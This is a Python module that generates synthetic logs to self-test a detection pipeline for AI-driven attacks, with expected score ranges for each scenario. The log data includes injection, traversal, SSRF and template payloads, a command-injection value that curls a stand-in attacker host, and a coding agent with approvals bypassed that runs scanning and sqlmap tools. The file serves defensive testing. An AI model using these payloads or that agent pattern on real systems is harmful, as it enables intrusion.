"""Synthetic logs for testing the pipeline. This module only writes log lines: it sends nothing and contacts nobody.

Outside addresses come from the documentation ranges of RFC 5737. Each scenario says what the result should be, so
`agentwarden selftest` can check a deployment, a changed threshold or a new rule pack.
"""
import json
import random
import tempfile
from pathlib import Path

START = 1_796_000_000          # 2026-11-29 UTC
BROWSERS = ["Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/142.0.0.0 Safari/537.36",
            "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/18.1 Safari/605.1.15",
            "Mozilla/5.0 (X11; Linux x86_64; rv:140.0) Gecko/20100101 Firefox/140.0"]


def web(ts, src, target, status=200, ua=BROWSERS[0], method="GET", referer="", host="shop.example"):
    stem, _, query = target.partition("?")
    return {"ts": round(ts, 3), "kind": "web", "src": src, "host": host, "cs-method": method, "cs-uri": target, "cs-uri-stem": stem, "cs-uri-query": query,
            "cs-host": host, "cs-user-agent": ua, "cs-referer": referer, "sc-status": status}


def process(ts, host, pid, ppid, image, command):
    return {"ts": ts, "kind": "process", "host": host, "product": "linux", "ProcessId": str(pid), "ParentProcessId": str(ppid), "Image": image, "CommandLine": command}


def named_framework(r):
    """ARTEX with its reported user agent and probe path."""
    t, out = START, []
    for target, status in (("/zzz-nonexistent-xyz123", 404), ("/login", 200), ("/api/v1/users?id=1%20union%20select%201,2", 403), ("/api/v1/export", 200)):
        t += r.uniform(4, 25)
        out.append(web(t, "203.0.113.10", target, status, "artex-pentest/1.0"))
    return out


def quiet_agent(r):
    """No framework string at all: ordinary clients, irregular pauses, a new technique after every refusal."""
    t, out, src = START, [], "203.0.113.20"
    tries = [("GET", "/", 200, 0), ("GET", "/robots.txt", 200, 1), ("GET", "/api/search?q=test", 200, 1), ("GET", "/api/search?q=1%27%20or%201=1--", 403, 1),
             ("GET", "/api/search?q=1%2527%2520or%25201%253D1", 403, 0), ("POST", "/api/search", 405, 2), ("GET", "/api/search?q=%7B%7B7*7%7D%7D", 500, 2),
             ("GET", "/api/search?q=$(id)", 403, 1), ("GET", "/api/search?q=;whoami", 500, 0), ("GET", "/api/search?q=../../etc/passwd", 403, 2),
             ("GET", "/api/search?q=..%252f..%252fetc%252fpasswd", 403, 1), ("GET", "/api/search?url=http://169.254.169.254/latest/meta-data/", 500, 2),
             ("GET", "/api/search?q=1/**/union/**/select/**/1", 500, 0)]
    clients = ["curl/8.9.1", "python-requests/2.32.3", BROWSERS[2]]
    for method, target, status, client in tries:
        t += r.choice([r.uniform(4, 9), r.uniform(12, 45)])
        out.append(web(t, src, target, status, clients[client], method))
        if r.random() < 0.6:
            out.append(web(t + r.uniform(0.2, 1.2), src, target, status, clients[client], method))
    return out


def rotating_agent(r):
    """One operator behind a residential proxy pool, a few requests per address."""
    payloads = ["/.env", "/.git/config", "/item?id=1%27%20or%201=1", "/view?f=../../../etc/passwd", "/wp-config.php.bak", "/t?n={{7*7}}"]
    return [web(START + n * 9 + r.uniform(0, 5), f"198.51.100.{1 + (n * 7) % 120}", r.choice(payloads), r.choice([403, 404, 500]), r.choice(BROWSERS)) for n in range(240)]


def exploit_and_callback(r):
    """An injection followed by a connection from the server back to the attacker, on a PentAGI worker port."""
    src, t = "203.0.113.30", START
    out = [web(t + n * r.uniform(5, 8), src, target, status, "python-requests/2.32.3") for n, (target, status) in enumerate(
        [("/cgi?h=1;id", 200), ("/cgi?h=1;uname", 200), ("/cgi?h=$(curl%20http://203.0.113.30:28004/a)", 200)])]
    return out + [{"ts": out[-1]["ts"] + 3, "kind": "net", "src": "10.0.0.5", "dst": src, "port": 28004, "proto": "tcp", "bytes_out": 900}]


def steady_spray(r):
    """One sign-in attempt a second across many accounts, then one that works."""
    out = [{"ts": START + n + r.uniform(-0.05, 0.05), "kind": "auth", "src": "203.0.113.40", "user": f"user{n % 45}@corp.example", "outcome": "failure"} for n in range(90)]
    return out + [{"ts": START + 95, "kind": "auth", "src": "203.0.113.40", "user": "user7@corp.example", "outcome": "success"}]


def agent_on_host(r):
    """A coding agent with approvals off runs attack tools through a shell. The agent is the grandparent."""
    out = [process(START, "build-07", 100, 1, "/usr/bin/node", "node /usr/lib/node_modules/@openai/codex/bin/codex.js exec --dangerously-bypass-approvals-and-sandbox")]
    for n, command in enumerate(["nmap -sV 10.0.4.0/24", "nuclei -u http://10.0.4.7", "ffuf -u http://10.0.4.7/FUZZ -w words.txt", "sqlmap -u http://10.0.4.7/?id=1 --batch"]):
        out.append(process(START + 40 * n + 5, "build-07", 200 + n, 100, "/bin/bash", f"bash -lc '{command}'"))
        out.append(process(START + 40 * n + 6, "build-07", 300 + n, 200 + n, "/usr/bin/" + command.split()[0], command))
    return out


def stolen_cloud_keys(r):
    """Several AWS identities checked in the same second, then bulk user data reads."""
    call = lambda ts, name, user, account, **p: {   # noqa: E731
        "eventTime": __import__("datetime").datetime.fromtimestamp(ts, __import__("datetime").timezone.utc).isoformat(), "eventSource": "sts.amazonaws.com", "eventName": name,
        "sourceIPAddress": "203.0.113.50", "userAgent": "aws-cli/2.31.0", "recipientAccountId": account, "userIdentity": {"type": "IAMUser", "arn": f"arn:aws:iam::{account}:user/{user}"},
        "requestParameters": p}
    out = [call(START + n * 0.2, "GetCallerIdentity", f"svc{n}", f"11111111111{n}") for n in range(4)]
    return out + [call(START + 20 + n * 0.01, "DescribeInstanceAttribute", "svc1", "111111111111", attribute="userData", instanceId=f"i-{n:08x}") for n in range(40)]


def tripwire_reader(r):
    """A client that reads the bait, solves the riddle and uses the decoy account, from two addresses."""
    base = {"kind": "tripwire", "token": "aaaabbbbcccc", "path": "/ops-portal/console/earth-ddddeeeeffff"}
    return [{**base, "ts": START, "src": "203.0.113.60", "event": "issued", "decoy_user": "svc-abcdefgh"}, {**base, "ts": START + 14, "src": "203.0.113.60", "event": "hit", "stage": "riddle"},
            {**base, "ts": START + 31, "src": "203.0.113.61", "event": "hit", "stage": "login"},
            {"ts": START + 60, "kind": "auth", "src": "203.0.113.61", "user": "svc-abcdefgh", "outcome": "failure"}]


def plain_scanner(r):
    """ffuf and nothing else: hostile, but not evidence of AI."""
    return [web(START + n * 0.02, "203.0.113.70", f"/word{n}", 404 if n % 40 else 200, "Fuzz Faster U Fool v2.1.0-dev") for n in range(600)]


def ordinary_traffic(r):
    """People, an office behind one address, a search engine, an uptime monitor, an API client and a developer with a coding agent."""
    out = []
    for person in range(25):
        t, src = START + r.uniform(0, 1200), f"198.51.100.{130 + person}"
        for page in range(r.randint(3, 14)):
            t += r.uniform(3, 70)
            target = r.choice(["/", "/cart", "/search?q=union+square+hotels", f"/product/{r.randint(1, 80)}", "/help?topic=select+a+size", "/missing-page"])
            out.append(web(t, src, target, 404 if "missing" in target else 200, BROWSERS[person % 3]))
            out += [web(t + 0.1 * k, src, f"/static/{k}.{x}", 200, BROWSERS[person % 3], referer="https://shop.example/") for k, x in enumerate(("css", "js", "png"))]
    out += [web(START + r.uniform(0, 1500), "198.51.100.200", f"/product/{r.randint(1, 80)}", 200, r.choice(BROWSERS)) for _ in range(400)]
    out += [web(START + n * 7 + r.uniform(0, 5), "198.51.100.210", f"/product/{n}", 404 if n % 12 == 0 else 200, "Mozilla/5.0 (compatible; Googlebot/2.1; +http://www.google.com/bot.html)") for n in range(200)]
    out += [web(START + n * 30, "198.51.100.220", "/health", 200, "uptime-monitor/3.1") for n in range(60)]
    out += [web(START + n * 4 + r.uniform(0, 2), "198.51.100.230", f"/api/v1/orders?page={n}", 200 if n % 9 else 429, "python-requests/2.32.3") for n in range(200)]
    out += [process(START + 10, "laptop-3", 50, 1, "/usr/local/bin/claude", "claude"), process(START + 20, "laptop-3", 51, 50, "/bin/zsh", "zsh -c npm test"),
            process(START + 21, "laptop-3", 52, 51, "/usr/bin/node", "node test.js")]
    out += [{"ts": START + n * 40, "kind": "auth", "src": "198.51.100.200", "user": f"staff{n}@corp.example", "outcome": "failure" if n % 6 == 0 else "success"} for n in range(40)]
    return out


# name -> (function, lowest risk, highest risk, lowest AI score, highest AI score) of the strongest incident
SCENARIOS = {
    "named-framework": (named_framework, 60, 100, 80, 100), "quiet-agent": (quiet_agent, 60, 100, 60, 100), "rotating-agent": (rotating_agent, 45, 100, 25, 100),
    "exploit-and-callback": (exploit_and_callback, 80, 100, 40, 100), "steady-spray": (steady_spray, 80, 100, 35, 100), "agent-on-host": (agent_on_host, 60, 100, 80, 100),
    "stolen-cloud-keys": (stolen_cloud_keys, 80, 100, 50, 100), "tripwire-reader": (tripwire_reader, 80, 100, 80, 100),
    "plain-scanner": (plain_scanner, 30, 100, 0, 30), "ordinary-traffic": (ordinary_traffic, 0, 34, 0, 34),
}


def rows(name, seed=7):
    return sorted(SCENARIOS[name][0](random.Random(seed)), key=lambda o: o.get("ts") or START)


def write(folder, names=None, seed=7):
    folder = Path(folder)
    folder.mkdir(parents=True, exist_ok=True)
    out = []
    for name in names or SCENARIOS:
        path = folder / f"{name}.jsonl"
        path.write_text("".join(json.dumps(o) + "\n" for o in rows(name, seed)), encoding="utf-8")
        out.append(path)
    return out


def selftest(run, seed=7):
    """Run every scenario by itself. run(paths) returns the ranked incidents. Yields one result per scenario."""
    with tempfile.TemporaryDirectory() as folder:
        for path in write(folder, seed=seed):
            _, r0, r1, a0, a1 = SCENARIOS[path.stem]
            found = run([path])
            risk, ai = max((i.risk for i in found), default=0), max((i.ai for i in found), default=0)
            yield {"scenario": path.stem, "risk": risk, "ai": ai, "expected": f"risk {r0}-{r1}, AI {a0}-{a1}", "ok": r0 <= risk <= r1 and a0 <= ai <= a1}
